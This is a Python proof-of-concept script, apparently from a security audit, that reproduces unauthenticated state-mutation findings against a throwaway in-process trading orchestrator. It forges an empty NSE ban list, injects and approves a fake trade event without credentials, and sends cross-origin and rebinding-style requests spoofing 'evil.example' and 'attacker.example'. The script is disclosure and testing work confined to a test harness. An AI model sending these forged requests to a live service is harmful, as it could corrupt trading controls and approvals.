"""R-001/R-002/R-003 reproduction against a THROWAWAY in-process Orchestrator (TestClient, temp sqlite, test settings with no credentials).
Usage: python repro_unauth_state_mutation.py <path-to-extracted-c2a4309>/mia
Never targets the running services. Prints status codes only."""
import sys, os, tempfile, json
from pathlib import Path
ROOT = Path(sys.argv[1]).resolve(); sys.path.insert(0, str(ROOT))
os.chdir(ROOT)
tmp = Path(tempfile.mkdtemp(prefix="R_throwaway_"))
os.environ["ORCHESTRATOR_DB_PATH"] = str(tmp / "o.sqlite3")
from fastapi.testclient import TestClient
from orchestrator.api import create_app
from orchestrator.storage import Repository
from orchestrator.tests.test_runtime import make_settings
settings = make_settings(tmp / "orchestrator.sqlite3", insight=False)
repo = Repository(settings.database_path); repo.initialize()
_cm = TestClient(create_app(settings, repo)); c = _cm.__enter__()   # same harness as the repo's own tests; temp DB, fake settings, no Kite credentials
def show(label, r): print(f"{label:78s} -> HTTP {r.status_code} {r.text[:110]!r}")
print("== A. what the guard stops (browser-style foreign requests)")
show("A1 POST ban-list, Origin: http://evil.example", c.post("/api/orchestrator/ban-list", json={"symbols": [], "source": "NSE"}, headers={"Origin": "http://evil.example"}))
show("A2 POST ban-list, Origin: null (sandboxed form)", c.post("/api/orchestrator/ban-list", json={"symbols": []}, headers={"Origin": "null"}))
show("A3 POST ban-list, Sec-Fetch-Site: cross-site, no Origin", c.post("/api/orchestrator/ban-list", json={"symbols": []}, headers={"Sec-Fetch-Site": "cross-site"}))
print("== B. what NOTHING stops (any local process: no Origin header, no credential)")
today = "2026-10-06"
show("B0 seed a real-looking NSE ban list [RELIANCE,SBIN]", c.post("/api/orchestrator/ban-list", json={"symbols": ["RELIANCE", "SBIN"], "as_of": today, "source": "NSE"}))
show("B1 forged EMPTY ban list claiming source NSE, same date", c.post("/api/orchestrator/ban-list", json={"symbols": [], "as_of": today, "source": "NSE"}))
print("   entries now:", c.get("/api/orchestrator/ban-list").json()["entries"], "loads:", c.get("/api/orchestrator/ban-list").json()["loads"][:1])
ev = {"event_id": "forged-1:TARGET_1_HIT", "event_type": "TARGET_1_HIT", "mode": "PAPER", "underlying": "NIFTY",
      "provider_symbol": "NFO:NIFTY26OCT25000CE", "event_timestamp": "2026-10-06T06:00:00+00:00", "setup": {"entry": 100, "target_1": 999}}
show("B2 inject forged TRACKER trade event into the approval inbox", c.post("/api/orchestrator/inbox/events", json=ev))
show("B3 approve it (no credential, no nonce, no actor recorded)", c.post("/api/orchestrator/inbox/forged-1:TARGET_1_HIT/approve"))
row = [i for i in c.get("/api/orchestrator/inbox").json()["items"] if i["event_id"] == ev["event_id"]][0]
print("   inbox row:", {k: row.get(k) for k in ("source", "category", "status", "forward_status")}, "history:", row.get("history"))
print("== C. rebinding-style read: browser GET, Host not loopback")
show("C1 GET inbox with Host: attacker.example + Sec-Fetch-Site: same-origin", c.get("/api/orchestrator/inbox", headers={"Host": "attacker.example:8001", "Sec-Fetch-Site": "same-origin"}))

_cm.__exit__(None, None, None)
